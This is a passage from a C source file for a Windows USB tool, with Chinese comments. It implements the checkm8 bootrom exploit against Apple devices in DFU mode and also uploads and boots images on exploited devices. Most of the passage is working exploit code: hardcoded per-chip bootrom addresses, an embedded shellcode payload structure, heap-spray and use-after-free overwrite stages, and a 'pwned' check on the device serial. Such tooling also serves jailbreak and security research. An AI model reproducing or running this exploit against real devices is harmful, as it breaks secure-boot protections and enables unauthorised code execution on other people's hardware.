            /* 内嵌 payload */
            l1 = (int)sizeof(g_notA9);   memcpy(nA9,  g_notA9,   sizeof(g_notA9));
            l2 = (int)sizeof(g_handler); memcpy(hReq, g_handler, sizeof(g_handler));
            printf("[G] blobs: notA9=%d handler=%d\n", l1, l2);

            l1 -= 52;   /* sizeof(notA9_armv7): pwnd[4] + 9 个 u32 */
            l2 -= 28;   /* sizeof(handle_checkm8_request_armv7): 7 个 u32 */

            memset(data, 0, sizeof(data));
            memcpy(data, nA9, l1);                       /* 188 -> 136 */

            s = (unsigned int *)(data + l1);             /* 结构体起点 */
            memcpy(s, " PWND:[gaster]", 14);             /* pwnd[4] */
            s[4]  = 0x10079800;   /* payload_dest */
            s[5]  = 0x10061A3C;   /* dfu_handle_bus_reset */
            s[6]  = 0x10061A24;   /* dfu_handle_request */
            s[7]  = l1 + 52;      /* payload_off  = 188 */
            s[8]  = l2 + 28;      /* payload_sz   = 180 */
            s[9]  = strstr(serial, "CPID:8955") ? 0x9B0C : 0x9ACC;   /* memcpy_addr */
            s[10] = 0x10061F80;   /* gUSBSerialNumber */
            s[11] = strstr(serial, "CPID:8955") ? 0x7C95 : 0x7C55;   /* usb_create_string_descriptor */
            s[12] = 0x100600D8;   /* usb_serial_number_string_descriptor */

            memcpy(data + l1 + 52, hReq, l2);
            h = (unsigned int *)(data + l1 + 52 + l2);
            h[0] = strstr(serial, "CPID:8955") ? 0x81A1 : 0x8161;     /* handle_interface_request */
            h[1] = 0x10000000;    /* insecure_memory_base */
            h[2] = 0x65786563;    /* EXEC */
            h[3] = 0x646F6E65;    /* DONE */
            h[4] = 0x6D656D63;    /* MEMC */
            h[5] = strstr(serial, "CPID:8955") ? 0x9B0C : 0x9ACC;     /* memcpy_addr */
            h[6] = strstr(serial, "CPID:8955") ? 0x7661 : 0x7621;     /* usb_core_do_transfer */

            {
                /* ---- gaster 的 RESET / SETUP / SPRAY 三个阶段 ---- */
                static unsigned char z64[0x40];
                unsigned char st[6];
                int k, i;

                memset(z64, 0, sizeof(z64));

                printf("[G0] RESET\n");
                do_ctrl_out(0x21, 1, 0, 0, 16, z64, &cc);
                printf("  dnload16 cc=%lu\n", cc);
                do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
                printf("  dnload0  cc=%lu\n", cc);
                for (k = 0; k < 8; k++) {
                    memset(st, 0, sizeof(st));
                    do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
                    printf("  status state=%u cc=%lu\n", st[4], cc);
                    if (st[4] == 8) break;
                    Sleep(20);
                }
                do_ctrl_out(0x21, 1, 0, 0, 0x40, z64, &cc);
                printf("  dnload64 cc=%lu\n", cc);

                printf("[G1] SETUP\n");
                for (k = 0; k < 20; k++) {
                    unsigned long sent = 0;
                    async_ctrl(0x21, 1, 0, 0, 0x800, data, 4000, &sent);
                    printf("  async sent=0x%lX\n", sent);
                    if (sent < 0x640) {
                        do_ctrl_out(0x00, 0, 0, 0, (int)(0x640 - sent), data, &cc);
                        printf("  push %lu cc=%lu\n", 0x640 - sent, cc);
                        if (cc == 6) break;
                    }
                    do_ctrl_out(0x21, 1, 0, 0, 0x40, z64, &cc);
                    Sleep(5);
                }
                if (k >= 20) { printf("SETUP failed\n"); return 1; }

                printf("[G2] SPRAY 659\n");
                for (i = 0; i < 659; i++) {
                    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
                    if (cc != 6 && (i % 50) == 0) printf("  i=%d cc=%lu\n", i, cc);
                }
                do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
                printf("  clr_status cc=%lu\n", cc);
                printf("[G3] PATCH\n");
            }

            {
                int total = l1 + 52 + l2 + 28;
                memset(ow, 0, sizeof(ow));
                *(unsigned int *)(ow + 20) = 0x10000000;   /* callback */

                do_ctrl_out(0x02, 3, 0, 0x80, 28, ow, &cc);
                printf("[G1] overwrite cc=%lu %s\n", cc, cc == 6 ? "STALL OK" : "want STALL");

                do_ctrl_out(0x21, 1, 0, 0, total, data, &cc);
                printf("[G2] data %d cc=%lu\n", total, cc);

                {
                    static unsigned char z[16];
                    do_ctrl_out(0x21, 1, 0, 0, 16, z, &cc);
                    printf("[G3] suffix cc=%lu\n", cc);
                }
                do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
                printf("[G4] zero cc=%lu\n", cc);

                for (int k = 0; k < 12; k++) {
                    unsigned char st[6];
                    memset(st, 0, sizeof(st));
                    do_ctrl(0xA1, 2, 0, 0, 6, st, &cc);
                    printf("  state=%u cc=%lu\n", st[4], cc);
                    if (st[4] == 8) break;
                    Sleep(50);
                }
            }

            Sleep(500);
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(300);
            read_serial(serial, sizeof(serial));
            printf("[G5] final: %s\n", serial);
            if (strstr(serial, "PWND:[")) printf("OK pwned(gaster)\n");
            else printf("FAIL not pwned\n");
            return 0;
        }

        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("[7] stall cc=%lu\n", cc);
        udelay(350);                    /* kit: stall -> leak = 353us */
        /* 抓包实测：这次 leak 在 1138µs 后被取消，随后 15µs 就发 overwrite。
           用 asc 主动取消（内部会复位端点），时长与抓包一致 */
        async_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, NULL, 1100, &sent);
        printf("[7b] leak sent=0x%lX (1100us 取消)\n", sent);
        {
            static const unsigned char ow[28] = {
                0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0x10,0,0,0,0
            };
            do_ctrl_out(0x00, 0, 0, 0, 28, ow, &cc);
            printf("[8] overwrite cc=%lu\n", cc);
        }
        /* 抓包：overwrite STALL -> payload 只隔 49µs */
        udelay(50);
        {
            static unsigned char payload[0x800];
            int plen;
            if (argc > 4) {
                /* 显式传了 payload 路径就优先用文件（调试用） */
                FILE *fp = fopen(argv[4], "rb");
                if (!fp) { printf("cannot open %s\n", argv[4]); return 1; }
                plen = (int)fread(payload, 1, sizeof(payload), fp);
                fclose(fp);
            } else {
                /* 默认用内嵌 payload（不依赖任何外部文件） */
                plen = (int)sizeof(g_payload_a6);
                memcpy(payload, g_payload_a6, sizeof(g_payload_a6));
            }
            do_ctrl_out(0x21, 1, 0, 0, plen, payload, &cc);
            printf("[9] payload %d cc=%lu %s\n", plen, cc, cc == 6 ? "STALL OK" : "want STALL");
        }

        Sleep(800);
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(300);
        read_serial(serial, sizeof(serial));
        printf("[10] final: %s\n", serial);
        if (strstr(serial, "PWND:[")) printf("OK pwned\n");
        else printf("FAIL not pwned\n");
        return 0;
    }

    /* send <file> [port]
       Recovery/DFU 里按块上传（wValue = 块号递增），每块后 GETSTATUS，
       收尾发零长度 DNLOAD（wValue = 块数）。这是 iBEC / DeviceTree /
       ramdisk / kernelcache 的标准发送方式。 */
    if (argc > 1 && strcmp(argv[1], "send") == 0) {
        unsigned long port = (argc > 3) ? strtoul(argv[3], NULL, 0) : 1;
        int nogs = (argc > 4 && strcmp(argv[4], "nogetstatus") == 0);
        int noreset = (argc > 4 && strcmp(argv[4], "noreset") == 0);
        FILE *fp;
        static unsigned char buf[8 << 20];
        size_t siz;
        unsigned long cc = 0, off = 0, idx = 0;
        unsigned char sk[8];
        LARGE_INTEGER tf, a0, a1, a2;

        if (argc < 3) { printf("usage: xtest send <file> [port] [nogetstatus]\n"); return 1; }
        fp = fopen(argv[2], "rb");
        if (!fp) { printf("cannot open %s\n", argv[2]); return 1; }
        siz = fread(buf, 1, sizeof(buf), fp);
        fclose(fp);
        printf("SEND %s  %zu bytes  getstatus=%d\n", argv[2], siz, !nogs);

        QueryPerformanceFrequency(&tf);
        ZeroMemory(sk, sizeof(sk));
        do_ctrl(0x00, 9, 1, 0, 0, sk, &cc);
        do_ctrl(0xA1, 5, 0, 0, 1, sk, &cc);
        printf("  state=%u\n", sk[0]);

        while (off < siz) {
            unsigned long n = (siz - off > 0x800) ? 0x800 : (unsigned long)(siz - off);
            /* 抓包：最后一块是 236 字节 = 220 数据 + 16 字节全零后缀 */
            if (off + n >= siz && n + 16 <= 0x800) {
                memset(buf + siz, 0, 16);
                n += 16;
            }
            unsigned long cc2 = 0;
            long long d1 = 0, d2 = 0;

            QueryPerformanceCounter(&a0);
            do_ctrl_out(0x21, 1, idx, 0, (int)n, buf + off, &cc);
            QueryPerformanceCounter(&a1);
            d1 = (a1.QuadPart - a0.QuadPart) * 1000 / tf.QuadPart;

            if (!nogs) {
                ZeroMemory(sk, sizeof(sk));
                do_ctrl(0xA1, 3, 0, 0, 6, sk, &cc2);
                QueryPerformanceCounter(&a2);
                d2 = (a2.QuadPart - a1.QuadPart) * 1000 / tf.QuadPart;
            }

            if (idx < 3 || (idx % 32) == 0)
                printf("  blk=%lu len=%lu dnload=%lldms(cc=%lu) getstatus=%lldms(cc=%lu,st=%u)\n",
                       idx, n, d1, cc, d2, cc2, sk[0]);
            off += n; idx++;
        }
        do_ctrl_out(0x21, 1, idx, 0, 0, NULL, &cc);
        printf("  done: %lu blocks, tail cc=%lu\n", idx, cc);
        {
            /* 抓包：零长度块之后还要发 GETSTATUS，设备才会 manifest 并跳转。
               字节格式：[0]bStatus [1..3]bPollTimeout [4]bState [5]pad
               到 state 7（dfuMANIFEST-WAIT-RESET）必须**立刻**复位端口，
               设备只在很短时间内等待这次复位。 */
            int k, st = 0;
            for (k = 0; k < 40; k++) {
                ZeroMemory(sk, sizeof(sk));
                do_ctrl(0xA1, 3, 0, 0, 6, sk, &cc);
                st = sk[4];
                if ((k % 8) == 0) printf("  manifest[%d] state=%u\n", k, st);
                if (st == 7) break;
                if (st == 2 || st == 0) break;
                Sleep(50);
            }
            printf("  final state=%d\n", st);
            if (st == 7 && !noreset) {
                unsigned long die[2] = { port, 0x103 };
                DWORD g = 0;
                printf("  resetting port to boot image...\n");
                ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            }
        }

        Sleep(2500);
        {
            unsigned long die[2] = { port, 0x103 };
            DWORD g = 0;
            unsigned char dd[18];
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            ZeroMemory(dd, sizeof(dd));
            do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
            printf("  after: VID=%04X PID=%04X\n", dd[8] | (dd[9] << 8), dd[10] | (dd[11] << 8));
        }
        return 0;
    }

    /* 按 ipwndfu 的方式在 DFU/pwned DFU 里启动一个镜像：
       xtest boot <文件> [端口]
       要点：所有 DNLOAD 的 wValue 都是 0（不是块序号），
             末尾零长度 DNLOAD + 3 次 GETSTATUS + USB 端口复位才触发跳转。 */
    if (argc > 2 && strcmp(argv[1], "boot") == 0) {
        FILE *f = fopen(argv[2], "rb");
        if (!f) { printf("打不开 %s\n", argv[2]); return 1; }
        fseek(f, 0, SEEK_END);
        long siz = ftell(f);
        fseek(f, 0, SEEK_SET);
        static unsigned char img[8 * 1024 * 1024];
        if (siz <= 0 || siz > (long)sizeof(img)) { printf("大小不对 %ld\n", siz); fclose(f); return 1; }
        if (fread(img, 1, siz, f) != (size_t)siz) { printf("读失败\n"); fclose(f); return 1; }
        fclose(f);

        unsigned long port = (argc > 3) ? strtoul(argv[3], NULL, 0) : 1;
        DWORD g = 0;
        unsigned long cc = 0;
        int blk = 0;
        long off = 0;

        printf("BOOT %s  %ld 字节  port=%lu\n", argv[2], siz, port);

        {
            unsigned char ct[4];
            ZeroMemory(ct, sizeof(ct));
            do_ctrl(0x00, 9, 1, 0, 0, ct, &cc);   /* SET_CONFIGURATION(1) */
            Sleep(3000);                          /* kit 在 payload 之后约 13s 才开始上传 */
            printf("  SET_CONFIGURATION cc=%lu\n", cc);
        }

        /* primepwn 的开头：先发 16 字节全零，再发零长度 DNLOAD，然后两次 GETSTATUS。
           抓包（ub.pcapng 同源）里上传 iBSS 前就是这三步，少一步设备就不认后面的块。 */
        BOOLEAN noprefix = (argc > 4 && strcmp(argv[4], "noprefix") == 0);
        if (!noprefix) {
            unsigned char z16[16];
            ZeroMemory(z16, sizeof(z16));
            do_ctrl_out(0x21, 1, 0, 0, 16, z16, &cc);
            printf("  前置：16 字节零 cc=%lu\n", cc);
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
            printf("  前置：零长度 DNLOAD cc=%lu\n", cc);
            for (int k = 0; k < 2; k++) {
                unsigned char s6[6];
                ZeroMemory(s6, sizeof(s6));
                do_ctrl(0xA1, 3, 0, 0, 6, s6, &cc);
            }
            printf("  前置：GETSTATUS x2 完成\n");
        }

        while (off < siz) {
            int n = (int)((siz - off) < 0x800 ? (siz - off) : 0x800);
            do_ctrl_out(0x21, 1, 0, 0, n, img + off, &cc);   /* wValue 恒为 0 */
            if (cc != 1 && blk > 0) {
                /* 前几块成功、之后连续失败 = 设备没准备好；立即中止，
                   不要每块白等 1.5 秒超时 */
                printf("  X 块=%d cc=%lu 失败，中止上传\n", blk, cc);
                break;
            }
            off += n; blk++;
            if ((blk % 8) == 0 || off >= siz)
                printf("  %ld/%ld  块=%d cc=%lu\n", off, siz, blk, cc);
        }

        /* 触发跳转：DFU_UPLOAD 零长度、wValue=0xFFFF。
           抓包里这一条之后设备立刻重枚举，而不是靠零长度 DNLOAD。 */
        do_ctrl_out(0xA1, 2, 0xFFFF, 0, 0, NULL, &cc);
        printf("  触发：A1/02 wValue=FFFF cc=%lu\n", cc);
        /* 看端口有没有断开重连：跳转成功必然 CSC=1 */
        {
            unsigned long cl = rdreg(0x00) & 0xFF;
            unsigned long poff = cl + 0x400 + (port - 1) * 0x10;
            int seen = 0;
            for (int i = 0; i < 50; i++) {
                unsigned long v = rdreg(poff);
                if (v & (1u << 17)) {
                    printf("  复位后 %dms 出现 CSC（设备断开重连 → 跳转了）\n", i * 100);
                    seen = 1;
                    break;
                }
                Sleep(100);
            }
            if (!seen) printf("  5 秒内无 CSC：设备根本没跳\n");
        }
        Sleep(1000);

        {
            unsigned long r2[2] = { port, 0x103 };       /* 重新枚举 + 寻址 */
            ioctl(IMAG_XHCI_PORT, r2, sizeof(r2), NULL, 0, &g);
        }
        Sleep(300);

        {
            unsigned char dd[18];
            ZeroMemory(dd, sizeof(dd));
            int rr = do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
            unsigned pid = dd[10] | (dd[11] << 8);
            printf("  复位后: rc=%d cc=%lu  %04X:%04X\n", rr, cc,
                   dd[8] | (dd[9] << 8), pid);
            if (pid == 0x1281 || pid == 0x1280 || pid == 0x1227)
                printf("  %s\n", pid == 0x1227 ? "仍在 DFU" : "已进入 Recovery（iBSS 跑起来了）");
            else
                printf("  PID=%04X（未知，可能正在切换）\n", pid);
        }
        return 0;
    }

    /* DFU 上传整个镜像并执行：xtest upload <文件> [端口] [块大小] */
    if (argc > 2 && strcmp(argv[1], "upload") == 0) {
        FILE *f = fopen(argv[2], "rb");
        if (!f) { printf("打不开 %s\n", argv[2]); return 1; }
        fseek(f, 0, SEEK_END);
        long siz = ftell(f);
        fseek(f, 0, SEEK_SET);
        static unsigned char img[8 * 1024 * 1024];
        if (siz <= 0 || siz > (long)sizeof(img)) { printf("大小不对 %ld\n", siz); fclose(f); return 1; }
        if (fread(img, 1, siz, f) != (size_t)siz) { printf("读失败\n"); fclose(f); return 1; }
        fclose(f);

        unsigned long port = (argc > 3) ? strtoul(argv[3], NULL, 0) : 1;
        unsigned chunk = (argc > 4) ? strtoul(argv[4], NULL, 0) : 0x800;
        if (chunk < 0x40 || chunk > 0x1000) chunk = 0x800;

        unsigned long die[2] = { port, 0x103 };
        if (argc > 5 && strcmp(argv[5], "keep") == 0) {
            die[1] = 3;      /* 不复位：pwned DFU 里设备已在位，复位可能把 payload 弄丢 */
        }
        DWORD g = 0;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        printf("UPLOAD %s  %ld 字节  块=%u  port=%lu\n", argv[2], siz, chunk, port);

        unsigned char d[64];
        unsigned long cc;
        ZeroMemory(d, sizeof(d));
        do_ctrl(0x80, 6, 0x0100, 0, 18, d, &cc);
        printf("  设备 %04X:%04X  MPS0=%u\n", d[8] | (d[9] << 8), d[10] | (d[11] << 8), d[7]);
        if (d[8] != 0xAC || d[9] != 0x05) { printf("  不是苹果设备，停\n"); return 1; }

        int block = 0;
        long off = 0;
        int fail = 0;
        while (off < siz) {
            int n = (int)((siz - off) < (long)chunk ? (siz - off) : (long)chunk);
            int r = do_ctrl_out(0x21, 1, block, 0, n, img + off, NULL);
            if (r) { printf("  块 %d 失败 rc=%d\n", block, r); fail = 1; break; }
            int st = dfu_wait_idle(200);
            if (st < 0 || st == 10 || st == 11) {           /* errDNLOAD / errVERIFY */
                printf("  块 %d 状态异常 st=%d\n", block, st); fail = 1; break;
            }
            block++;
            off += n;
            if ((block % 16) == 0 || off >= siz)
                printf("  %ld/%ld 字节  块=%d  state=%d\n", off, siz, block, st);
        }
        if (fail) return 1;

        printf("  上传完成，发执行（wLength=0，wValue=%d）\n", block);
        do_ctrl_out(0x21, 1, block, 0, 0, NULL, NULL);
        /* 执行后设备会断开重枚举，不能再用 GETSTATUS 轮询 —— 那会一路超时。
           先看端口有没有 CSC（设备真的断开重连过 = 跳转成功的直接证据）。 */
        {
            unsigned long cl = rdreg(0x00) & 0xFF;
            unsigned long poff = cl + 0x400 + (port - 1) * 0x10;
            int seen = 0;
            for (int i = 0; i < 40; i++) {
                unsigned long v = rdreg(poff);
                if (v & (1u << 17)) {
                    printf("  CSC 置位（%dms）PORTSC=%08lX → 设备断开重连过\n", i * 100, v);
                    seen = 1;
                    break;
                }
                Sleep(100);
            }
            if (!seen) printf("  4 秒内没有 CSC：设备可能根本没跳转\n");
        }
        Sleep(500);

        /* 设备执行后会重新枚举：复位端口再读描述符 */
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(500);
        ZeroMemory(d, sizeof(d));
        int rr = do_ctrl(0x80, 6, 0x0100, 0, 18, d, &cc);
        printf("  执行后: rc=%d cc=%lu  %04X:%04X\n", rr, cc,
               d[8] | (d[9] << 8), d[10] | (d[11] << 8));
        if (d[10] == 0x81 && d[11] == 0x12)
            printf("  ✓ 已进入 Recovery 模式（iBSS 跑起来了）\n");
        else if (d[10] == 0x27 && d[11] == 0x12)
            printf("  仍在 DFU：payload 没被执行或签名未通过\n");
        else
            printf("  状态未知（可能正在重启）\n");
        return 0;
    }

    /* generic ctrl: xtest ctrl <rt> <req> <val> <idx> <len> [hexdata]
       用来发任意控制传输（含 DFU 类请求）。前五个参数按十六进制解析。 */
    if (argc > 6 && strcmp(argv[1], "ctrl") == 0) {
        CTRL_REQ q;
        ZeroMemory(&q, sizeof(q));
        q.rt  = strtoul(argv[2], NULL, 16);
        q.req = strtoul(argv[3], NULL, 16);
        q.val = strtoul(argv[4], NULL, 16);
        q.idx = strtoul(argv[5], NULL, 16);
        q.len = strtoul(argv[6], NULL, 10);
        q.timeout = 1000;
        if (q.len > 4096) { printf("len too big\n"); return 1; }
        /* METHOD_BUFFERED 下输入必须 = 头部 + 数据，data 要跟着结构体一起传 */
        static unsigned char inbuf[4096 + 64];
        static unsigned char out[4096 + 64];
        ZeroMemory(inbuf, sizeof(inbuf));
        ZeroMemory(out, sizeof(out));
        memcpy(inbuf, &q, sizeof(q));
        if (argc > 7 && (q.rt & 0x80) == 0) {
            unsigned char *p = inbuf + sizeof(CTRL_REQ);
            const char *h = argv[7];
            unsigned n = 0;
            while (*h && n < q.len) {
                unsigned v;
                while (*h == 32 || *h == 44) h++;
                if (!*h) break;
                if (sscanf(h, "%2x", &v) != 1) break;
                p[n++] = (unsigned char)v;
                h += 2;
            }
            q.len = n;
            memcpy(inbuf, &q, sizeof(q));
        }
        r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + q.len, out, sizeof(out), NULL);
        CTRL_REQ *rr = (CTRL_REQ *)out;
        unsigned char *d = out + sizeof(CTRL_REQ);
        printf("CTRL rt=%02lX req=%02lX val=%04lX idx=%04lX len=%lu -> rc=%d cc=%lu NT=%08lX\n",
               q.rt, q.req, q.val, q.idx, q.len, r, rr->outcc, rr->outnt);
        printf("  data(%lu): ", q.len);
        for (unsigned i = 0; i < q.len && i < 256; i++) printf("%02X ", d[i]);
        printf("\n");
        return 0;
    }

    /* watch <port> [秒]
       拔插后在**毫秒级**完成复位并读序列号，用于验证
       "拔插窗口只有几秒"的假设（人工来回要几十秒）。 */
    if (argc > 1 && strcmp(argv[1], "watch") == 0) {
        unsigned long port  = (argc > 2) ? strtoul(argv[2], NULL, 0) : 1;
        unsigned long secs  = (argc > 3) ? strtoul(argv[3], NULL, 0) : 120;
        unsigned long want  = (argc > 4) ? strtoul(argv[4], NULL, 0) : 1;
        unsigned long off   = caplen + 0x400 + (port - 1) * 0x10;
        unsigned long done  = 0, i;
        int gone = 0;

        printf("WATCH port %lu  %lu 秒内等待拔插 %lu 次\n", port, secs, want);
        fflush(stdout);

        for (i = 0; i < secs * 10 && done < want; i++) {
            unsigned long v = rdreg(off);
            unsigned long ccs = v & 1;

            if (!ccs && !gone) { gone = 1; printf("  [%lu ms] 已断开\n", i * 100); fflush(stdout); }
            if (ccs && gone) {
                gone = 0;
                done++;
                printf("  [%lu ms] 第 %lu 次重新插入\n", i * 100, done);
                fflush(stdout);
                if (done >= want) {
                    unsigned long die[2] = { port, 0x103 };
                    DWORD g = 0;
                    char serial[256];
                    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
                    ZeroMemory(serial, sizeof(serial));
                    read_serial(serial, sizeof(serial));
                    printf("  SERIAL: %s\n", serial);
                    printf("  %s\n", strstr(serial, "PWND:[") ? "*** PWND 还在 ***" : "PWND 没了");
                    fflush(stdout);
                    return 0;
                }
            }
            Sleep(100);
        }
        printf("  超时：只等到 %lu 次（需要 %lu 次）\n", done, want);
        return 1;
    }

    if (argc > 1 && strcmp(argv[1], "beep") == 0) {
        Beep(880, 350);
        return 0;
    }

    /* find：在所有已连接的端口上找 Apple 设备（换机器时不用再猜端口号） */
    if (argc > 1 && strcmp(argv[1], "find") == 0) {
        int found = -1;
        for (unsigned p = 1; p <= info.MaxPorts; p++) {
            unsigned long die2[2];
            DWORD g2 = 0;
            char ser[256];
            if (!(info.Connected & (1u << (p - 1)))) continue;
            die2[0] = p; die2[1] = 0x103;
            ioctl(IMAG_XHCI_PORT, die2, sizeof(die2), NULL, 0, &g2);
            ZeroMemory(ser, sizeof(ser));
            read_serial(ser, sizeof(ser));
            if (strstr(ser, "CPID:")) {
                printf("PORT %u  %s\n", p, ser);
                if (found < 0) found = (int)p;
            } else {
                printf("PORT %u  非 Apple 设备（%.20s）\n", p, ser);
            }
        }
        printf("RESULT %d\n", found);
        return found > 0 ? 0 : 1;
    }

    if (argc > 1 && strcmp(argv[1], "ports") == 0) {
        for (unsigned p = 1; p <= info.MaxPorts; p++) {
            unsigned long off = caplen + 0x400 + (p - 1) * 0x10;
            unsigned long v = rdreg(off);
            printf("P%02u PORTSC=0x%08lX CCS=%lu PED=%lu PRC=%lu CSC=%lu PLS=%lu SPD=%lu PP=%lu\n",
                   p, v, v & 1, (v >> 1) & 1, (v >> 21) & 1, (v >> 17) & 1,
                   (v >> 5) & 0xF, (v >> 10) & 0xF, (v >> 9) & 1);
        }
        return 0;
    }

    printf("CONNECTED:");
    int first = -1;
    for (unsigned i = 0; i < 32 && i < info.MaxPorts; i++)
        if (info.Connected & (1u << i)) { printf(" %u", i + 1); if (first < 0) first = (int)i + 1; }
    printf("\n");

    if (argc > 1 && strcmp(argv[1], "reset") == 0) {
        unsigned long port = (argc > 2) ? strtoul(argv[2], NULL, 0) : (unsigned long)(first > 0 ? first : 1);
        unsigned long diag[4] = {0, 0, 0, 0};
        unsigned long req2[2];
        req2[0] = port;
        req2[1] = (argc > 3) ? strtoul(argv[3], NULL, 0) : 3;
        { DWORD gotb = 0;
          r = ioctl(IMAG_XHCI_PORT, req2, sizeof(req2), diag, sizeof(diag), &gotb);
          printf("  (返回 %lu 字节)\n", gotb); }
        printf("PORT%lu reset+address rc=%d\n", port, r);
        printf("  诊断: 失败阶段=%lu PORTSC=0x%08lX Slot=%lu NT=0x%08lX\n",
               diag[0], diag[1], diag[2], diag[3]);
        if (r || diag[3] != 0 || diag[0] != 3) {
            printf("  → 复位/寻址没走完，不读描述符（避免空指针）\n");
            return 1;
        }

        /* 按 Linux 抓包的实测：第一次 GET_DESCRIPTOR 的 wLength 是 0x40(64)，
           不是 18。设备 bMaxPacketSize0=64，Linux 一次读满一个最大包。
           这里先试 64，失败再退回 18，一次运行就能对比两种长度。 */
        CTRL_REQ q;
        unsigned char buf[640];
        unsigned long cc64 = 0, nt64 = 0;
        int ok64 = 0;

        ZeroMemory(&q, sizeof(q));
        q.rt = 0x80; q.req = 6; q.val = 0x0100; q.idx = 0; q.len = 64; q.timeout = 500;
        ZeroMemory(buf, sizeof(buf));
        r = ioctl(IMAG_XHCI_CTRL, &q, sizeof(q), buf, sizeof(buf), NULL);
        CTRL_REQ *qr = (CTRL_REQ *)buf;
        unsigned char *dat = buf + sizeof(CTRL_REQ);
        cc64 = qr->outcc; nt64 = qr->outnt;
        ok64 = (dat[1] == 1);
        printf("GET_DESC len=64  cc=%lu NT=%08lX\n", cc64, nt64);
        printf("  数据: ");
        for (int i = 0; i < 32; i++) printf("%02X ", dat[i]);
        printf("\n");
        if (ok64)
            printf("  ✓ bLength=%u VID=%04X PID=%04X (len=64 成功)\n",
                   dat[0], dat[8] | (dat[9] << 8), dat[10] | (dat[11] << 8));

        if (!ok64) {
            ZeroMemory(&q, sizeof(q));
            q.rt = 0x80; q.req = 6; q.val = 0x0100; q.idx = 0; q.len = 18; q.timeout = 500;
            ZeroMemory(buf, sizeof(buf));
            r = ioctl(IMAG_XHCI_CTRL, &q, sizeof(q), buf, sizeof(buf), NULL);
            qr = (CTRL_REQ *)buf;
            dat = buf + sizeof(CTRL_REQ);
            printf("GET_DESC len=18  cc=%lu NT=%08lX\n", qr->outcc, qr->outnt);
            printf("  数据: ");
            for (int i = 0; i < 32; i++) printf("%02X ", dat[i]);
            printf("\n");
            if (dat[1] == 1)
                printf("  ✓ bLength=%u VID=%04X PID=%04X (len=18 成功)\n",
                       dat[0], dat[8] | (dat[9] << 8), dat[10] | (dat[11] << 8));
        }
        return 0;
    }

    return 0;
}
